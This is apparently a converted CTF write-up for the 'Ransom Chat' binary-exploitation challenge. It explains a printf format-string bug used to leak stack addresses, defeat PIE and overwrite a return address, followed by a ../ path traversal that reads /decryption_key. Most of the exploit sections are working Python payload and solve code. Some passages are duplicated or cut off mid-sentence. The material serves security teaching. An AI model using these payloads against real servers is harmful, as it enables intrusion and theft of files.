# Ransom Chat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9018CC9F29BD4C14`
> Repository: hax1ng/bcs-ctf-2026
> Original path: pwn/ransom-chat/README.md
> Source: https://github.com/hax1ng/bcs-ctf-2026/blob/0fa033bed8311d2d33e6f1ba4046f641ceefeefe/pwn/ransom-chat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Bcs CTF 2026
**Difficulty:** 

## Description

We've been hit by ransomware. The attackers demanded payment and provided a custom messaging server and session ID to negotiate. We refuse to pay. Our intelligence team managed to acquire the exact compiled binary their server is running, and we've learned the decryption keys are stored in /decryption_key on their system. Your task is to analyze the software, find a vulnerability, and counter-attack their server to recover the key. Connect to server at CHALLENGE_HOST:PORT So the goal is spelled out for us: break into the attackers' chat server and read the file /decryption_key off their box. We're handed the exact binary they're running (challenge/ransom).

## Concept

Reproduce the documented solution for Ransom Chat and recover the flag.

## Objective

Reproduce the documented solution for Ransom Chat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 6/6 snippets parsed; none executed.

## Indicators

- Initial Analysis / Recon
- 1. A format string in the failed owner login
- 2. Leak the stack → defeat PIE → find the return address
- 3. Format-string write → redirect execution into the admin dashboard

## Tools

python, strings, file

## Phases

### recon: Initial Analysis / Recon

Basic triage on the binary: Key facts that shape the whole attack: 32-bit i386, PIE (so code addresses are randomized), dynamically linked, and — nicely — not stripped, so function names are visible. GNU_STACK is RW (non-executable stack, so no shellcode-on-stack) and there's a GNU_RELRO segment. No literal <REDACTED_FLAG>

**Expected:** $ file ransom
ELF 32-bit LSB pie executable, Intel 80386, dynamically linked, not stripped

### analysis: 1. A format string in the failed owner login

When you join a session and try (and fail) an owner login, the code loads the session's stored owner name and feeds it straight into printf — as the *format string*, not as an argument: That's a textbook format string vulnerability. And crucially, we control the owner name when we create the session. So we can plant format specifiers and have the server interpret them. Format strings give us two superpowers: %p to leak stack values, and %n/%hn to write to memory.

```c
printf(owner_name);   // at ELF offset 0x1c2f — attacker controls owner_name
```

**Fallback:** When you join a session and try (and fail) an owner login, the code loads the session's stored owner name and feeds it straight into printf — as the *format string*, not as an argument: That's a textbook format string vulnerability.

### analysis: 2. Leak the stack → defeat PIE → find the return address

First we use %p to read memory. Create a session named: Those two positional arguments land exactly on the saved registers of the calling frame. When the failed login triggers the printf, the server leaks: arg 378 → the caller's saved main EBP (main_ebp) arg 379 → the return address back into main, which is PIE_base + 0x23c2 From the return PC we recover the randomized base, and from main's EBP we locate the slot on the stack that holds join_session's own return address: admin_dashboard() (at pi

```python
pie         = return_pc - 0x23c2     # undo PIE randomization
admin       = pie + 0x1ed3           # the hidden admin_dashboard() function
return_slot = main_ebp - 0x2c        # where join_session's return address lives
```

**Expected:** %378$p.%379$p

**Fallback:** When the failed login triggers the printf, the server leaks: arg 378 → the caller's saved main EBP (main_ebp) arg 379 → the return address back into main, which is PIE_base + 0x23c2 From the return PC we recover the randomized base, and from main's EBP we locate the slot on the stack that holds join

### analysis: 3. Format-string write → redirect execution into the admin dashboard

Now we use the *write* side of the format string. We create a second session whose name both performs a %hn write and carries the address to write to. The %hn writes a 16-bit value (a halfword) equal to the running character count, so we pad the output to admin & 0xffff characters first: %{admin & 0xffff}c prints that many characters, setting printf's output counter to the low 16 bits of the admin address. %293$hn writes that counter (as a halfword) to whatever pointer sits at positional argumen

```python
fmt     = f"%{admin & 0xffff}c%293$hn".encode()
payload = fmt + b"\0" + b"A" * (21 - len(fmt) - 1) + struct.pack("<I", return_slot)
```

**Expected:** output to admin & 0xffff characters first: %{admin & 0xffff}c prints that many characters, setting printf's output counter to the low 16 bits of the admin address.

### analysis: 3. Format-string write → redirect execution into the admin dashboard (command 2)

Now we use the *write* side of the format string. We create a second session whose name both performs a %hn write and carries the address to write to. The %hn writes a 16-bit value (a halfword) equal to the running character count, so we pad the output to admin & 0xffff characters first: %{admin & 0xffff}c prints that many characters, setting printf's output counter to the low 16 bits of the admin address. %293$hn writes that counter (as a halfword) to whatever pointer sits at positional argumen

```python
if (admin ^ return_pc) & 0xffff0000:
    raise RuntimeError('Unlucky PIE alignment: reconnect and retry')
```

**Expected:** output to admin & 0xffff characters first: %{admin & 0xffff}c prints that many characters, setting printf's output counter to the low 16 bits of the admin address.

### analysis: 4. Path traversal in the admin "read session"

Once we're in the admin dashboard, its "read session" feature builds a path by concatenating our input onto a fixed prefix — with no validation: So feeding it ../../../../../../../../decryption_key (directory traversal) walks out of ./sessions/ and reads any file the server process can access — including /decryption_key. solve.py builds this automatically: any absolute --path gets prefixed with ../ × 16.

```python
target = args.path
if target.startswith('/'):
    target = '../' * 16 + target.lstrip('/')   # escape ./sessions/
```

**Expected:** ./sessions/

### exploitation: Exploitation

Full chain: solve.py. It drives the whole thing over a single TCP connection. The menu interaction is wrapped in two helpers: create(name) — menu option 1, sets the session name, parses the returned Session ID / Secret. join(session_id) — menu option 2, picks owner login, sends a bogus owner name + wrong secret to trip the vulnerable printf, and returns whatever it printed. The end-to-end flow: Run it: There's one bit of luck involved: a given connection may land on a PIE alignment where the low

```python
# 1) Leak: create a session whose name is a format string, then fail an owner login
sid, _ = create(b'%378$p.%379$p')
leak   = join(sid)
main_ebp, return_pc = (int(x, 16) for x in re.search(rb'for (0x[0-9a-f]+)\.(0x[0-9a-f]+)', leak).groups())

pie         = return_pc - 0x23c2
admin       = pie + 0x1ed3
return_slot = main_ebp - 0x2c

# 2) Write: overwrite join_session's return address with admin_dashboard
fmt     = f'%{admin & 0xffff}c%293$hn'.encode()
payload = fmt + b'\0' + b'A' * (21 - len(fmt) - 1) + struct.pack('<I', return_slot)
sid, _  = create(payload)
join(sid)                       # on return, we land in the admin dashboard

# 3) Traversal: use the admin "read session" to read /decryption_key
until(b'=== ADMIN DASHBOARD ===')
until(b'Choice: ');                 line(b'1')
until(b'Enter Session ID to read: '); line(target)   # ../*16 + decryption_key
print(until(b'----- END -----').decode(errors='replace'))
```

**Expected:** returned Session ID / Secret.

### exploitation: Exploitation (command 2)

Full chain: solve.py. It drives the whole thing over a single TCP connection. The menu interaction is wrapped in two helpers: create(name) — menu option 1, sets the session name, parses the returned Session ID / Secret. join(session_id) — menu option 2, picks owner login, sends a bogus owner name + wrong secret to trip the vulnerable printf, and returns whatever it printed. The end-to-end flow: Run it: There's one bit of luck involved: a given connection may land on a PIE alignment where the low

```bash
python3 solve.py --host CHALLENGE_HOST --port PORT --path /decryption_key
```

**Expected:** returned Session ID / Secret.

### flag_recovery: Flag Retrieval

When the stars align, the admin reader dumps the contents of /decryption_key between its BEGIN/END markers: Flag: <REDACTED_FLAG>

**Expected:** ----- BEGIN -----
<REDACTED_FLAG>
----- END -----

## Lessons Learned

- printf(user_string) is the whole ballgame. A single uncontrolled format string gave us both an arbitrary read (%p leaks) and an arbitrary write (%hn) — enough to beat PIE *and* redirect execution.
- Leak before you write. On a PIE binary you can't overwrite a return address until you know where it is; positional %p specifiers (%378$p, %379$p) walked the stack to the exact saved EBP and return PC we needed.
- %hn writes only 16 bits, so a format-string return-address overwrite can require a favorable ASLR alignment. Detect the bad case and reconnect rather than fighting it.
- Don't forget the easy bug at the end. After all that memory-corruption work, the final read was a plain, unvalidated path traversal (../ × 16) — a reminder to audit every feature a hidden/privileged code path exposes.
- The provided 32-bit PIE binary is included under challenge/ransom for reproducibility.

## Source

- Repository: `hax1ng/bcs-ctf-2026`
- Path: `pwn/ransom-chat/README.md`
- Commit: `0fa033bed8311d2d33e6f1ba4046f641ceefeefe`
- URL: https://github.com/hax1ng/bcs-ctf-2026/blob/0fa033bed8311d2d33e6f1ba4046f641ceefeefe/pwn/ransom-chat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
